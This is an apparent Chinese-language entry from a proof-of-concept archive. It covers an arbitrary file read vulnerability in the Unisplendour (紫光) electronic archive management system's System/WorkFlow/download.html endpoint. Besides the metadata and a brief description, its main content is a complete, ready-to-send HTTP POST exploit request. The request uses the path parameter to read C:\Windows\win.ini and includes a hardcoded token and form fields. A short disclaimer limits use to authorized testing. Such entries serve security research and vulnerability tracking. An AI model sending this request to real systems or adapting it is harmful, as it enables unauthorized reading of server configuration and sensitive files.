---
title: 紫光电子档案管理系统 System/WorkFlow/download.html 文件读取漏洞
cve: ''
severity: 高危
type: 文件读取,HW-2025
vendor: 紫光
product: 紫光电子档案管理系统
published: '2025-07-07'
poc: Public
language: http
source: https://gobysec.net/updates#Unisplendour
biupoc_url: https://poc.biu.life/ti/Acd40B9ezcwl940VHgjCLJ4anOl1o-UkfAVMHEMqhm7GcaNnA0Cg61id_3A17yTFxFrssfoqtMTBriI-V0-oMCS1lFSbTmDSS3nee1Jwn5BYm1U6LyFsumkZe5qugSYky226de_c8NUVYg
references:
- https://rivers.chaitin.cn/vuldb/c6627893-73ad-4992-9a55-956c42fc6f4b
- https://nosec.org/m/share/5890.html
- https://github.com/kk12-30/2025hvv
- https://www.gm7.org/archives/4454
---

# 紫光电子档案管理系统 System/WorkFlow/download.html 文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Acd40B9ezcwl940VHgjCLJ4anOl1o-UkfAVMHEMqhm7GcaNnA0Cg61id_3A17yTFxFrssfoqtMTBriI-V0-oMCS1lFSbTmDSS3nee1Jwn5BYm1U6LyFsumkZe5qugSYky226de_c8NUVYg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：文件读取,HW-2025
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2025-07-07
- **PoC 状态**：Public

## 描述

紫光电子档案管理系统是一款用于电子档案管理的专业软件，提供高效的档案存储、管理和检索功能。该系统的 System/WorkFlow/download.html 接口存在任意文件读取漏洞，攻击者可以通过构造恶意请求读取服务器上的任意文件，如系统配置文件、敏感数据文件等，可能导致敏感信息泄露。

## PoC

```http
POST /System/WorkFlow/download.html?path=C:\Windows\win.ini HTTP/1.1
Host: 
Accept-Encoding: gzip, deflate, br
Connection: keep-alive
Content-Length: 387
Content-Type: multipart/form-data; boundary=----qhriwu7zbxvopwczt4pf
User-Agent: Mozilla/5.0 (Knoppix; Linux x86_64; rv:133.0) Gecko/20100101 Firefox/133.0
X-Requested-With: XMLHttpRequest

------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="userID"

admin
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="fondsid"

1
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="comid"

1
------qhriwu7zbxvopwczt4pf
Content-Disposition: form-data; name="token"

5117e82385cef4c12547fdd4c028b97a1-1
------qhriwu7zbxvopwczt4pf--
```

独立文件：[`pocs/2025/2025_紫光电子档案管理系统-system-workflow-download-html-文件读取漏洞.http`](../../pocs/2025/2025_紫光电子档案管理系统-system-workflow-download-html-文件读取漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#Unisplendour
- https://rivers.chaitin.cn/vuldb/c6627893-73ad-4992-9a55-956c42fc6f4b
- https://nosec.org/m/share/5890.html
- https://github.com/kk12-30/2025hvv
- https://www.gm7.org/archives/4454
